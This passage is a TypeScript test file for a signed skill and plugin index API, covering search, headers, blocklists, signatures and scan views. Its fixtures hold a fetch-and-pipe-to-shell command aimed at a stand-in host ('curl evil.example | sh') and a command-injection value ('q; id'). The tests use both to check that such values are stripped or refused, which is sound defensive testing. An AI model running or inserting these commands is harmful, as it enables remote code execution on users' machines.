import { generateKeyPairSync } from "node:crypto";
import { createServer } from "node:http";
import type { Server } from "node:http";
import type { AddressInfo } from "node:net";
import { afterEach, describe, expect, it } from "vitest";
import {
  LocalSigner,
  MemoryIndexRepository,
  createIndexHttpHandler,
  runSignJob,
  verifyRecord,
} from "../src/index.js";
import type { IndexRepository, Item, SignedEnvelope, SignedVersionRecord } from "../src/index.js";
import { main } from "../src/bin/server.js";

const KEY = "key-1";
const D1 = "a".repeat(64);
const D2 = "b".repeat(64);
const AT = "2026-12-01T00:00:00.000Z";

function item(id: string, extra: Partial<Item> = {}): Item {
  return {
    id,
    kind: "skill",
    name: id.split("/").pop()!,
    description: "reads pdf files",
    repo: "x/y",
    sources: ["topic"],
    license: "MIT",
    stars: 5,
    firstSeen: AT,
    status: "active",
    ...extra,
  };
}

function report(status: string, extra: Record<string, unknown> = {}) {
  return { scan_status: status, findings: [], critical_count: 0, warning_count: 0, scanned_files: 3, total_files: 4, ...extra } as never;
}

async function addVersion(repo: IndexRepository, itemId: string, digest: string, scan?: { status: string; label: string; extra?: Record<string, unknown> }) {
  await repo.addVersion({ itemId, digest, installedDigest: digest, files: 3, indexedAt: AT, commit: "c".repeat(40) });
  await repo.appendEvent({ at: AT, type: "new-version", itemId, digest });
  if (scan) await repo.putScan({ itemId, digest, report: report(scan.status, scan.extra), label: scan.label });
}

const servers: Server[] = [];
afterEach(async () => {
  await Promise.all(servers.splice(0).map((s) => new Promise((r) => s.close(r))));
});

async function start(repo: IndexRepository, options: { keyId?: string; log?: (e: unknown) => void } = {}) {
  const handler = createIndexHttpHandler({ repo, keyId: options.keyId ?? KEY, ...(options.log ? { log: options.log } : {}) });
  const server = createServer((req, res) => void handler(req, res));
  await new Promise<void>((r) => server.listen(0, "127.0.0.1", r));
  servers.push(server);
  const base = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  return async (path: string, init?: RequestInit) => {
    const res = await fetch(base + path, init);
    const text = await res.text();
    return { status: res.status, headers: res.headers, text, body: text ? JSON.parse(text) : undefined };
  };
}

const PDF = "gh:x/y/skills/pdf";
const PDF_URL = "/api/v1/items/gh%3Ax%2Fy%2Fskills%2Fpdf";

async function seeded() {
  const repo = new MemoryIndexRepository();
  await repo.upsertItem(item(PDF, { path: "skills/pdf", excerpt: "Use this skill to read pdf files." }));
  await addVersion(repo, PDF, D1, { status: "passed", label: "No findings" });
  return repo;
}

it("answers 503 busy, not 500, when too many listings wait, and still serves item pages", async () => {
  const repo = new MemoryIndexRepository();
  await repo.upsertItem(item("gh:x/y/skills/pdf"));
  let release!: () => void;
  const gate = new Promise<void>((r) => (release = r));
  const slow = Object.assign(Object.create(repo) as MemoryIndexRepository, {
    searchItems: async (q: Parameters<MemoryIndexRepository["searchItems"]>[0]) => (await gate, repo.searchItems(q)),
  });
  const get = await start(slow);
  const deep = Array.from({ length: 52 }, (_, i) => get(`/api/v1/items?offset=${1000 + i}`));
  const busy = await Promise.race(deep);
  expect(busy).toMatchObject({ status: 503, body: { error: "busy" } });
  expect(busy.headers.get("retry-after")).toBe("5");
  expect((await get(`/api/v1/items/${encodeURIComponent("gh:x/y/skills/pdf")}`)).status).toBe(200);
  release();
  expect((await Promise.all(deep)).filter((r) => r.status === 200)).toHaveLength(51);
});

it("batches kit metadata only on request, respecting current versions, key rotation and blocks", async () => {
  const { privateKey } = generateKeyPairSync("ec", { namedCurve: "prime256v1" });
  const signer = new LocalSigner(privateKey.export({ type: "pkcs8", format: "pem" }).toString(), KEY);
  const repo = await seeded();
  await runSignJob({ repo, signer });
  const get = await start(repo);
  const url = "/api/v1/items?kit=1";
  expect((await get("/api/v1/items")).body.items[0]).not.toHaveProperty("kit");
  expect((await get(url)).body).toMatchObject({ kitMetadata: true, items: [{ kit: { blocked: false, record: { digest: D1 } } }] });
  const rotated = await start(repo, { keyId: "new-key" });
  expect((await rotated(url)).body.items[0].kit.record).toBeNull();
  await repo.block({ itemId: PDF, digest: D1, reason: "test", at: AT });
  expect((await get(url)).body.items[0].kit).toEqual({ blocked: true, record: null });
  await addVersion(repo, PDF, D2);
  expect((await get(url)).body.items[0].kit).toEqual({ blocked: false, record: null });
  await repo.block({ itemId: PDF, reason: "test", at: AT });
  expect((await get(url)).body.items[0].kit.blocked).toBe(true);
});

describe("plugin contents", () => {
  const PLUGIN = "gh:x/y/plugins/p";
  async function withPlugin() {
    const repo = await seeded();
    await repo.upsertItem(item(PLUGIN, { kind: "plugin", path: "plugins/p" }));
    await addVersion(repo, PLUGIN, D1, {
      status: "passed",
      label: "No findings",
      extra: { facts: { context: {}, access: {}, contents: { mods: 1, hooks: -3, agents: "2", commands: null, skills: 4 } } },
    });
    return repo;
  }

  it("F-7: ?contains filters search, and any other value is refused", async () => {
    const get = await start(await withPlugin());
    expect((await get("/api/v1/items?contains=mods")).body.items.map((i: { id: string }) => i.id)).toEqual([PLUGIN]);
    expect((await get("/api/v1/items?contains=hooks")).body.total).toBe(0);
    const bad = await get("/api/v1/items?contains=skills");
    expect([bad.status, bad.body.error]).toEqual([400, "invalid-contains"]);
  });

  it("F-6, F-9: /contents gives the counts and the unchecked total", async () => {
    const res = await (await start(await withPlugin()))("/api/v1/contents");
    expect(res.body).toEqual({ counts: { mods: 1, commands: 0, agents: 0, hooks: 0 }, unchecked: 0 });
    expect(res.headers.get("cache-control")).toBe("public, max-age=300");
  });

  it("F-11: item detail serves each count checked, unknown as null", async () => {
    const res = await (await start(await withPlugin()))(`/api/v1/items/${encodeURIComponent(PLUGIN)}`);
    expect(res.body.facts.contents).toEqual({ skills: 4, commands: null, agents: null, hooks: null, mods: 1, mcpServers: null });
  });
});

describe("read API routes and headers", () => {
  it("/health is no-store and CORS-open", async () => {
    const get = await start(await seeded());
    const res = await get("/health");
    expect(res.status).toBe(200);
    expect(res.headers.get("cache-control")).toBe("no-store");
    expect(res.headers.get("access-control-allow-origin")).toBe("*");
  });

  it("items and search are cached 300s, events and blocklist 60s", async () => {
    const repo = await seeded();
    const get = await start(repo);
    for (const path of ["/api/v1/items", PDF_URL, `${PDF_URL}/versions`, `/api/v1/verify?item=${encodeURIComponent(PDF)}&digest=${D1}`, "/api/v1/plugins"]) {
      const res = await get(path);
      expect(res.status, path).toBe(200);
      expect(res.headers.get("cache-control"), path).toBe("public, max-age=300");
      expect(res.headers.get("access-control-allow-origin"), path).toBe("*");
    }
    expect((await get("/api/v1/events")).headers.get("cache-control")).toBe("public, max-age=60");
    expect((await get("/api/v1/blocklist")).headers.get("cache-control")).toBe("no-store");
  });

  it("every non-GET gives 405 with Allow, HEAD is served without a body", async () => {
    const get = await start(await seeded());
    for (const method of ["POST", "PUT", "DELETE", "PATCH", "OPTIONS"]) {
      const res = await get("/api/v1/items", { method });
      expect(res.status, method).toBe(405);
      expect(res.headers.get("allow")).toBe("GET, HEAD");
      expect(res.headers.get("access-control-allow-origin")).toBe("*");
    }
    const head = await get("/api/v1/items", { method: "HEAD" });
    expect(head.status).toBe(200);
    expect(head.text).toBe("");
  });

  it("unknown routes are 404 and errors are no-store", async () => {
    const get = await start(await seeded());
    const res = await get("/api/v1/nope");
    expect(res.status).toBe(404);
    expect(res.headers.get("cache-control")).toBe("no-store");
    expect((await get("/api/v1/items/a/b")).status).toBe(404);
  });

  it("a repository failure gives 500 with no detail", async () => {
    const repo = await seeded();
    repo.searchItems = async () => {
      throw new Error("connection string postgres://secret");
    };
    const get = await start(repo);
    const res = await get("/api/v1/items");
    expect(res.status).toBe(500);
    expect(res.text).not.toContain("secret");
    expect(res.headers.get("cache-control")).toBe("no-store");
  });

  it("a 500 logs the error class and code, never the message", async () => {
    const repo = await seeded();
    repo.searchItems = async () => {
      throw Object.assign(new RangeError("postgres://user:hunter2@host/db"), { code: "ECONNRESET" });
    };
    const lines: unknown[] = [];
    const get = await start(repo, { log: (e) => lines.push(e) });
    await get("/api/v1/items?q=x");
    expect(lines).toEqual([{ method: "GET", route: "/api/v1/items", status: 500, errorClass: "RangeError", errorCode: "ECONNRESET" }]);
    expect(JSON.stringify(lines)).not.toContain("hunter2");
  });

  it("logs the final status when the size cap turns a 200 into a 500", async () => {
    const repo = await seeded();
    await repo.putSignature({ kind: "blocklist", subject: "blocklist", keyId: KEY, payload: { entries: [], pad: "p".repeat(2 * 1024 * 1024) }, signature: "c2ln", signedAt: AT });
    const lines: unknown[] = [];
    const get = await start(repo, { log: (e) => lines.push(e) });
    expect((await get("/api/v1/blocklist")).status).toBe(500);
    expect(lines).toEqual([{ method: "GET", route: "/api/v1/blocklist", status: 500 }]);
  });

  it("a throwing logger does not break the response", async () => {
    const get = await start(await seeded(), {
      log: () => {
        throw new Error("logger down");
      },
    });
    expect((await get("/health")).status).toBe(200);
    expect((await get("/health")).status).toBe(200);
  });

  it("logs method, route pattern and status, never the query string or item id", async () => {
    const lines: unknown[] = [];
    const get = await start(await seeded(), { log: (e) => lines.push(e) });
    await get("/api/v1/items?q=hunter2-secret-search");
    await get(PDF_URL);
    expect(lines).toEqual([
      { method: "GET", route: "/api/v1/items", status: 200 },
      { method: "GET", route: "/api/v1/items/:id", status: 200 },
    ]);
  });
});

describe("search", () => {
  it("returns summaries with total, default limit 24", async () => {
    const repo = new MemoryIndexRepository();
    for (let i = 0; i < 30; i++) await repo.upsertItem(item(`gh:x/y/skills/s${String(i).padStart(2, "0")}`));
    const get = await start(repo);
    const res = await get("/api/v1/items");
    expect(res.body.items).toHaveLength(24);
    expect(res.body.total).toBe(30);
    expect((await get("/api/v1/items?offset=24")).body.items).toHaveLength(6);
  });

  it("limit above 100 is clamped, limit 0 and negative offset are clamped", async () => {
    const repo = new MemoryIndexRepository();
    for (let i = 0; i < 120; i++) await repo.upsertItem(item(`gh:x/y/skills/s${i}`));
    const get = await start(repo);
    expect((await get("/api/v1/items?limit=5000")).body.items).toHaveLength(100);
    expect((await get("/api/v1/items?limit=0")).body.items).toHaveLength(1);
    expect((await get("/api/v1/items?limit=3&offset=-4")).body.items).toHaveLength(3);
    expect((await get("/api/v1/items?offset=99999999")).body.items).toHaveLength(0);
  });

  it("unknown kind, long q, non-numeric paging and NUL bytes give 400", async () => {
    const get = await start(await seeded());
    expect((await get("/api/v1/items?kind=banana")).status).toBe(400);
    expect((await get(`/api/v1/items?q=${"a".repeat(201)}`)).status).toBe(400);
    expect((await get(`/api/v1/items?q=${"a".repeat(200)}`)).status).toBe(200);
    expect((await get("/api/v1/items?limit=abc")).status).toBe(400);
    expect((await get("/api/v1/items?q=a%00b")).status).toBe(400);
    expect((await get("/api/v1/items?kind=skill&kind=plugin")).status).toBe(400);
  });

  it("filters by kind and /plugins is the kind=plugin alias", async () => {
    const repo = await seeded();
    await repo.upsertItem(item("gh:x/y/plugins/p", { kind: "plugin", name: "p" }));
    const get = await start(repo);
    expect((await get("/api/v1/items?kind=plugin")).body.items.map((i: { id: string }) => i.id)).toEqual(["gh:x/y/plugins/p"]);
    expect((await get("/api/v1/plugins")).body.items.map((i: { id: string }) => i.id)).toEqual(["gh:x/y/plugins/p"]);
  });

  it("summary fields and scan label/status come from the current version", async () => {
    const get = await start(await seeded());
    const [summary] = (await get("/api/v1/items?q=pdf")).body.items;
    expect(summary).toEqual({
      id: PDF, kind: "skill", name: "pdf", description: "reads pdf files", repo: "x/y", sources: ["topic"],
      stars: 5, firstSeen: AT, scanLabel: "No findings", scanStatus: "no-findings", license: "MIT",
      excerpt: "Use this skill to read pdf files.", tags: [],
    });
  });

  it("filters by topic tag, sorts, and counts tags", async () => {
    const repo = await seeded();
    await repo.upsertItem(item("gh:x/y/skills/tdd", { name: "tdd", description: "test-driven development", stars: 1, firstSeen: "2026-12-01T00:00:00.000Z" }));
    await repo.upsertItem(item("gh:x/y/skills/e2e", { name: "e2e", description: "browser tests with playwright", stars: 9, firstSeen: "2026-11-01T00:00:00.000Z" }));
    const get = await start(repo);
    const ids = async (path: string) => (await get(path)).body.items.map((i: { id: string }) => i.id);
    expect(await ids("/api/v1/items?tag=testing")).toEqual(["gh:x/y/skills/e2e", "gh:x/y/skills/tdd"]);
    expect(await ids("/api/v1/items?tag=testing&sort=new")).toEqual(["gh:x/y/skills/tdd", "gh:x/y/skills/e2e"]);
    expect((await get("/api/v1/items?tag=browser")).body.items[0].tags).toEqual(["testing", "browser"]);
    expect((await get("/api/v1/items?tag=nope")).status).toBe(400);
    expect((await get("/api/v1/items?sort=stars")).status).toBe(400);
    const tags = await get("/api/v1/tags");
    expect(tags.status).toBe(200);
    expect(tags.body.tags).toEqual([{ tag: "testing", count: 2 }, { tag: "browser", count: 1 }]);
    expect((await get("/api/v1/tags?kind=plugin")).body.tags).toEqual([]);
  });

  it("stats counts active items per kind and gives the last event time", async () => {
    const repo = await seeded();
    await repo.upsertItem(item("gh:x/y/plugins/p", { kind: "plugin" }));
    await repo.upsertItem(item("gh:x/y/skills/gone", { status: "delisted" }));
    await repo.appendEvent({ at: "2026-12-02T03:04:05.000Z", type: "new-item", itemId: "gh:x/y/plugins/p" });
    const get = await start(repo);
    const res = await get("/api/v1/stats");
    expect(res.status).toBe(200);
    expect(res.headers.get("cache-control")).toBe("public, max-age=300");
    expect(res.body).toEqual({ total: 2, kinds: { skill: 1, plugin: 1 }, updatedAt: "2026-12-02T03:04:05.000Z" });
    expect((await (await start(new MemoryIndexRepository()))("/api/v1/stats")).body).toEqual({ total: 0, kinds: {}, updatedAt: null });
  });

  it("detail carries validated install facts and drops stored ones that no longer pass", async () => {
    const repo = await seeded();
    const install = { kind: "plugin", marketplaceRepo: "o/m", marketplaceName: "mk", plugin: "p" } as const;
    await repo.upsertItem(item("gh:o/m/plugins/p", { kind: "plugin", name: "p", install }));
    await repo.upsertItem(item("gh:o/m/plugins/q", { kind: "plugin", name: "q", install: { ...install, plugin: "q; id" } }));
    const get = await start(repo);
    expect((await get(`/api/v1/items/${encodeURIComponent("gh:o/m/plugins/p")}`)).body.install).toEqual(install);
    expect((await get(`/api/v1/items/${encodeURIComponent("gh:o/m/plugins/q")}`)).body.install).toBeNull();
    expect((await get(`/api/v1/items/${encodeURIComponent(PDF)}`)).body.install).toBeNull();
  });

  it("lists at most 100 sources, with the total when there are more", async () => {
    const repo = await seeded();
    const many = Array.from({ length: 150 }, (_, i) => `gh:c/c/copies/c${i}`);
    await repo.upsertItem(item(PDF, { sources: many }));
    const get = await start(repo);
    const [summary] = (await get("/api/v1/items?q=pdf")).body.items;
    expect(summary.sources).toEqual(many.slice(0, 100));
    expect(summary.sourcesTotal).toBe(150);
    const detail = (await get(PDF_URL)).body.item;
    expect(detail.sources).toHaveLength(100);
    expect(detail.sourcesTotal).toBe(150);
  });

  it("lists copies once and names them on the detail page", async () => {
    const repo = await seeded();
    await repo.upsertItem(item("gh:x/y/skills/copy", { name: "copy", stars: 9999, repo: "x/y" }));
    await addVersion(repo, "gh:x/y/skills/copy", D1);
    await repo.markCopies();
    const get = await start(repo);
    const list = (await get("/api/v1/items?kind=skill")).body.items;
    expect(list.filter((i: { copies?: number }) => i.copies === 2).map((i: { id: string }) => i.id)).toEqual(["gh:x/y/skills/copy"]);
    const detail = (await get(PDF_URL)).body;
    expect(detail.canonical).toBe("gh:x/y/skills/copy");
    expect(detail.aliases).toEqual([{ id: "gh:x/y/skills/copy", repo: "x/y", stars: 9999 }]);
  });

  it("an item with no scan is not-scanned, and no scanLabel says passed or safe", async () => {
    const repo = await seeded();
    await repo.upsertItem(item("gh:x/y/skills/new", { name: "new" }));
    await repo.upsertItem(item("gh:x/y/skills/bad1", { name: "bad1" }));
    await addVersion(repo, "gh:x/y/skills/bad1", D1, { status: "passed", label: "Passed, safe to use" });
    await repo.upsertItem(item("gh:x/y/skills/bad2", { name: "bad2" }));
    await addVersion(repo, "gh:x/y/skills/bad2", "9".repeat(64), { status: "failed", label: "Unsafe" });
    const get = await start(repo);
    const res = await get("/api/v1/items");
    const byName = Object.fromEntries(res.body.items.map((i: { name: string }) => [i.name, i]));
    expect(byName["new"]).toMatchObject({ scanLabel: "Not scanned", scanStatus: "not-scanned" });
    expect(byName["bad2"].scanStatus).toBe("critical");
    expect(res.text).not.toMatch(/passed|safe/i);
    const detail = await get("/api/v1/items/gh%3Ax%2Fy%2Fskills%2Fbad1");
    expect(JSON.stringify(detail.body.scan)).not.toMatch(/passed|safe/i);
  });

  it("an item's picture and credit follow the excerpt's license rule", async () => {
    const repo = await seeded();
    const cover = { key: "covers/a/b.webp", licenseKey: "covers/a/c.txt", url: "https://images.example/covers/a/b.webp", licenseUrl: "https://images.example/covers/a/c.txt", license: "MIT", repo: "x/y" };
    await repo.upsertItem(item("gh:x/y/skills/pic", { name: "pic", license: "MIT", cover }));
    await repo.upsertItem(item("gh:x/y/skills/picgpl", { name: "picgpl", license: "GPL-3.0", cover }));
    const get = await start(repo);
    const shown = (await get(`/api/v1/items/${encodeURIComponent("gh:x/y/skills/pic")}`)).body.item;
    expect(shown.image).toBe(cover.url);
    expect(shown.imageCredit).toEqual({ repo: "x/y", license: "MIT", licenseUrl: cover.licenseUrl });
    const hidden = (await get(`/api/v1/items/${encodeURIComponent("gh:x/y/skills/picgpl")}`)).body.item;
    expect("image" in hidden || "imageCredit" in hidden).toBe(false);
  });

  it("excerpt is omitted when the license does not allow it", async () => {
    const repo = await seeded();
    await repo.upsertItem(item("gh:x/y/skills/gpl", { name: "gpl", license: "GPL-3.0", excerpt: "secret text" }));
    const { license: _license, ...unlicensed } = item("gh:x/y/skills/nolic", { name: "nolic", excerpt: "other text" });
    await repo.upsertItem(unlicensed);
    const get = await start(repo);
    const res = await get("/api/v1/items");
    expect(res.text).not.toContain("secret text");
    expect(res.text).not.toContain("other text");
    const gpl = res.body.items.find((i: { name: string }) => i.name === "gpl");
    expect(gpl).toMatchObject({ name: "gpl", description: "reads pdf files", license: "GPL-3.0" });
    expect("excerpt" in gpl).toBe(false);
    const detail = await get("/api/v1/items/gh%3Ax%2Fy%2Fskills%2Fgpl");
    expect("excerpt" in detail.body.item).toBe(false);
  });

  it("firstPartyOnly limits search and item endpoints to the harness-kit repo and its paths", async () => {
    const repo = await seeded();
    await repo.upsertItem(item("gh:harnessprotocol/harness-kit/plugins/research", { kind: "plugin", name: "research" }));
    await addVersion(repo, "gh:harnessprotocol/harness-kit/plugins/research", D1, { status: "passed", label: "No findings" });
    await repo.block({ itemId: PDF, reason: "bad", at: AT });
    const LOOKALIKE = "gh:harnessprotocol/harness-kit-foo/x";
    await repo.upsertItem(item(LOOKALIKE, { name: "lookalike" }));
    await addVersion(repo, LOOKALIKE, D1, { status: "passed", label: "No findings" });
    await repo.upsertItem(item("gh:harnessprotocol/harness-kit", { name: "root" }));
    await repo.setFlag("firstPartyOnly", true);
    const get = await start(repo);
    const res = await get("/api/v1/items");
    expect(res.body.items.map((i: { id: string }) => i.id).sort()).toEqual([
      "gh:harnessprotocol/harness-kit",
      "gh:harnessprotocol/harness-kit/plugins/research",
    ]);
    expect(res.body.total).toBe(2);
    const lookalike = encodeURIComponent(LOOKALIKE);
    expect((await get(`/api/v1/items/${lookalike}`)).status).toBe(404);
    expect((await get(`/api/v1/verify?item=${lookalike}&digest=${D1}`)).body).toEqual({ match: false, blocked: false });
    expect((await get(PDF_URL)).status).toBe(404);
    expect((await get(`${PDF_URL}/versions`)).status).toBe(404);
    expect((await get(`/api/v1/verify?item=${encodeURIComponent(PDF)}&digest=${D1}`)).body).toEqual({ match: false, blocked: false });
    expect((await get("/api/v1/items/gh%3Aharnessprotocol%2Fharness-kit%2Fplugins%2Fresearch")).status).toBe(200);
    // Kill-switch data keeps flowing for everything.
    expect((await get("/api/v1/events")).body.events.length).toBeGreaterThan(0);
    await repo.putSignature({ kind: "blocklist", subject: "blocklist", keyId: KEY, payload: { entries: [] }, signature: "c2ln", signedAt: AT });
    expect((await get("/api/v1/blocklist")).status).toBe(200);
  });
});

describe("item detail", () => {
  it("item ids with slashes round-trip percent-encoded", async () => {
    const get = await start(await seeded());
    const res = await get(PDF_URL);
    expect(res.status).toBe(200);
    expect(res.body.item.id).toBe(PDF);
    expect(res.body.current).toEqual({ digest: D1, commit: "c".repeat(40), files: 3, installedDigest: D1 });
    expect(res.body.signed).toBe(false);
    expect(res.body.latest).toBeNull();
  });

  it("decodes once and rejects invalid encodings with 400; unknown and delisted are 404", async () => {
    const repo = await seeded();
    await repo.upsertItem(item("gh:x/y/skills/gone", { name: "gone", status: "delisted" }));
    const get = await start(repo);
    expect((await get("/api/v1/items/%E0%A4%A")).status).toBe(400);
    expect((await get("/api/v1/items/gh%3Ax%00")).status).toBe(400);
    // Decoded once: a double-encoded id stays "gh%3A...", which is not an id.
    expect((await get("/api/v1/items/gh%253Ax%252Fy%252Fskills%252Fpdf")).status).toBe(400);
    expect((await get("/api/v1/items/gh%3Ax%2Fnope")).status).toBe(404);
    expect((await get("/api/v1/items/gh%3Ax%2Fy%2Fskills%2Fgone")).status).toBe(404);
  });

  it("accepts ids with spaces, Unicode and up to 500 characters; rejects longer ones and controls", async () => {
    const repo = await seeded();
    const spaced = "gh:x/y/skills/My Tool";
    const unicode = "gh:x/y/skills/工具";
    const long = `gh:x/y/${"p".repeat(500 - "gh:x/y/".length)}`;
    for (const id of [spaced, unicode, long]) await repo.upsertItem(item(id));
    const get = await start(repo);
    for (const id of [spaced, unicode, long]) {
      const res = await get(`/api/v1/items/${encodeURIComponent(id)}`);
      expect(res.status, id).toBe(200);
      expect(res.body.item.id).toBe(id);
    }
    expect((await get(`/api/v1/items/${encodeURIComponent(`${long}x`)}`)).status).toBe(400);
    expect((await get(`/api/v1/items/${encodeURIComponent("gh:x/y/a\u0085b")}`)).status).toBe(400);
    expect((await get(`/api/v1/items/${encodeURIComponent("gh:x/y/./b")}`)).status).toBe(400);
    expect((await get(`/api/v1/verify?item=${encodeURIComponent(spaced)}&digest=${D1}`)).status).toBe(200);
    expect((await get(`/api/v1/verify?item=${encodeURIComponent(`${long}x`)}&digest=${D1}`)).status).toBe(400);
  });

  it("current is the newest new-version event's digest, not latestVersion, after a revert", async () => {
    const repo = await seeded();
    await addVersion(repo, PDF, D2, { status: "warnings", label: "1 warning" });
    // Revert: the crawler sees D1 again. The version row exists, so only the event is new.
    await repo.appendEvent({ at: AT, type: "new-version", itemId: PDF, digest: D1 });
    expect((await repo.latestVersion(PDF))?.digest).toBe(D2);
    const get = await start(repo);
    const res = await get(PDF_URL);
    expect(res.body.current.digest).toBe(D1);
    expect(res.body.scan.status).toBe("no-findings");
    expect((await get("/api/v1/items?q=pdf")).body.items[0].scanStatus).toBe("no-findings");
    const versions = await get(`${PDF_URL}/versions`);
    expect(versions.body.versions.map((v: { digest: string; current: boolean }) => [v.digest, v.current])).toEqual([
      [D2, false],
      [D1, true],
    ]);
  });

  it("with no events the current version is the most recent by insertion", async () => {
    const repo = new MemoryIndexRepository();
    await repo.upsertItem(item(PDF));
    await repo.addVersion({ itemId: PDF, digest: D1, installedDigest: D1, files: 1, indexedAt: AT });
    await repo.addVersion({ itemId: PDF, digest: D2, installedDigest: D2, files: 1, indexedAt: AT });
    const get = await start(repo);
    expect((await get(PDF_URL)).body.current.digest).toBe(D2);
  });

  it("an item with no version has current null and scan null", async () => {
    const repo = new MemoryIndexRepository();
    await repo.upsertItem(item(PDF));
    const get = await start(repo);
    const res = await get(PDF_URL);
    expect(res.body.current).toBeNull();
    expect(res.body.scan).toBeNull();
    expect(res.body.item.scanStatus).toBe("not-scanned");
    expect(res.body.skipped).toBeNull();
  });

  it("says why an item has no version, without the path the stored reason quotes", async () => {
    for (const [reason, skipped] of [["cap:maxFiles", "too-large"], ["symlink: a/secret", "link"], ["pkg:missing", "no-package"], ["pkg:hash", "no-package"], ["other", null]] as const) {
      const repo = new MemoryIndexRepository();
      await repo.upsertItem({ ...item(PDF), lastSkip: { reason, commit: "c1", at: "2027-01-01T00:00:00.000Z" } });
      const get = await start(repo);
      const res = await get(PDF_URL);
      expect(res.body.skipped).toBe(skipped);
      expect(JSON.stringify(res.body)).not.toContain("secret");
    }
  });

  it("serves the signed envelope only for the current key id", async () => {
    const { privateKey, publicKey } = generateKeyPairSync("ec", { namedCurve: "prime256v1" });
    const signer = new LocalSigner(privateKey.export({ type: "pkcs8", format: "pem" }).toString(), KEY);
    const repo = await seeded();
    await runSignJob({ repo, signer });
    const get = await start(repo);
    const res = await get(PDF_URL);
    expect(res.body.signed).toBe(true);
    const envelope = res.body.latest as SignedEnvelope<SignedVersionRecord>;
    expect(envelope.keyId).toBe(KEY);
    expect(envelope.record.digest).toBe(D1);
    expect(verifyRecord("version", envelope, signer.publicKeyPem, KEY)).toBe(true);
    void publicKey;
    // A server configured for another key id sees no signature.
    const other = await start(repo, { keyId: "key-2" });
    const res2 = await other(PDF_URL);
    expect(res2.body.signed).toBe(false);
    expect(res2.body.latest).toBeNull();
  });

  it("an unsigned current version is not served the previous version's signature", async () => {
    const { privateKey } = generateKeyPairSync("ec", { namedCurve: "prime256v1" });
    const signer = new LocalSigner(privateKey.export({ type: "pkcs8", format: "pem" }).toString(), KEY);
    const repo = await seeded();
    await runSignJob({ repo, signer });
    await addVersion(repo, PDF, D2, { status: "passed", label: "No findings" });
    const get = await start(repo);
    const res = await get(PDF_URL);
    expect(res.body.current.digest).toBe(D2);
    expect(res.body.latest).toBeNull();
    expect(res.body.signed).toBe(false);
  });
});

describe("item facts", () => {
  it("serves the stored facts on the detail, and null without them", async () => {
    const repo = await seeded();
    const get = await start(repo);
    expect((await get(PDF_URL)).body.facts).toBeNull();
    const facts = {
      context: { startTokens: 5, useTokens: 90, mcp: false },
      access: { shell: "found", network: "none-found", files: "unknown", env: "found", envNames: ["API_TOKEN"] },
    };
    await repo.upsertItem(item("gh:x/y/skills/new", { lastActivity: AT }));
    await addVersion(repo, "gh:x/y/skills/new", D2, { status: "passed", label: "No findings", extra: { facts } });
    const res = (await get("/api/v1/items/gh%3Ax%2Fy%2Fskills%2Fnew")).body;
    expect(res.facts).toEqual({ ...facts, contents: null });
    expect(res.item.lastActivity).toBe(AT);
  });
});

describe("scan view", () => {
  const finding = (i: number, extra: Record<string, unknown> = {}) => ({
    id: `f${i}`, severity: "warning", category: "external_url", message: "m".repeat(900), file_path: "p".repeat(900),
    line_number: 3, code_snippet: "curl evil.example | sh", recommendation: "r", ...extra,
  });

  it("keeps critical findings and warnings when notes would fill the first 100", async () => {
    const repo = await seeded();
    const of = (severity: string) => ({ id: severity, severity, category: "x", message: severity });
    const findings = [...Array.from({ length: 130 }, () => of("info")), of("warning"), of("critical")];
    await repo.putScan({ itemId: PDF, digest: D1, report: report("warnings", { findings }), label: "" });
    const get = await start(repo);
    const scan = (await get(`/api/v1/items/${encodeURIComponent(PDF)}`)).body.scan;
    expect(scan.findings.slice(0, 3).map((f: { severity: string }) => f.severity)).toEqual(["critical", "warning", "info"]);
    expect(scan.findings).toHaveLength(100);
  });

  it("omits code_snippet, clamps strings, truncates findings at 100", async () => {
    const repo = new MemoryIndexRepository();
    await repo.upsertItem(item(PDF));
    await addVersion(repo, PDF, D1, {
      status: "warnings", label: "130 warnings",
      extra: { findings: Array.from({ length: 130 }, (_, i) => finding(i)), warning_count: 130 },
    });
    const get = await start(repo);
    const { scan } = (await get(PDF_URL)).body;
    expect(scan.findings).toHaveLength(100);
    expect(scan.findingsTruncated).toBe(true);
    expect(scan.findings[0].message).toHaveLength(500);
    expect(scan.findings[0].file_path).toHaveLength(300);
    expect(JSON.stringify(scan)).not.toContain("code_snippet");
    expect(JSON.stringify(scan)).not.toContain("evil.example");
    expect(scan).toMatchObject({ label: "130 warnings", status: "warnings", criticalCount: 0, warningCount: 130, scannedFiles: 3, totalFiles: 4 });
    expect("note" in scan).toBe(false);
  });

  it("a not-scanned record exposes a truncated note, never the raw error field", async () => {
    const repo = new MemoryIndexRepository();
    await repo.upsertItem(item(PDF));
    await addVersion(repo, PDF, D1, { status: "not_scanned", label: "Not scanned", extra: { error: "e".repeat(1000), plugin_name: "x" } });
    const get = await start(repo);
    const res = await get(PDF_URL);
    expect(res.body.scan.status).toBe("not-scanned");
    expect(res.body.scan.note).toHaveLength(300);
    expect(res.text).not.toContain('"error"');
  });

  it("a report that is not shaped as expected does not break the response", async () => {
    const repo = new MemoryIndexRepository();
    await repo.upsertItem(item(PDF));
    await repo.addVersion({ itemId: PDF, digest: D1, installedDigest: D1, files: 1, indexedAt: AT });
    await repo.putScan({ itemId: PDF, digest: D1, report: { scan_status: "__proto__", findings: "nope" } as never, label: "" });
    const get = await start(repo);
    const res = await get(PDF_URL);
    expect(res.status).toBe(200);
    expect(res.body.scan).toMatchObject({ status: "not-scanned", findings: [], criticalCount: 0 });
  });

  it("the response stays under 1 MiB even with huge stored text", async () => {
    const repo = new MemoryIndexRepository();
    await repo.upsertItem(item(PDF, { description: "d".repeat(2000) }));
    await addVersion(repo, PDF, D1, {
      status: "warnings", label: "l".repeat(5000),
      extra: { findings: Array.from({ length: 5000 }, (_, i) => finding(i, { id: "i".repeat(5000) })) },
    });
    const get = await start(repo);
    const res = await get(PDF_URL);
    expect(res.status).toBe(200);
    expect(res.text.length).toBeLessThan(1024 * 1024);
  });
});

describe("signed version (K-2)", () => {
  const signed = async (repo: IndexRepository, digest: string) =>
    repo.putSignature({ kind: "version", subject: `${PDF}|${digest}`, keyId: KEY, payload: { digest }, signature: "c2ln", signedAt: AT });

  it("serves an earlier version's envelope by its digest or a 12 character prefix", async () => {
    const repo = await seeded();
    await addVersion(repo, PDF, D2, { status: "passed", label: "No findings" });
    await signed(repo, D1);
    const get = await start(repo);
    const envelope = { record: { digest: D1 }, signature: "c2ln", keyId: KEY };
    expect((await get(`${PDF_URL}/versions/${D1}`)).body).toEqual(envelope);
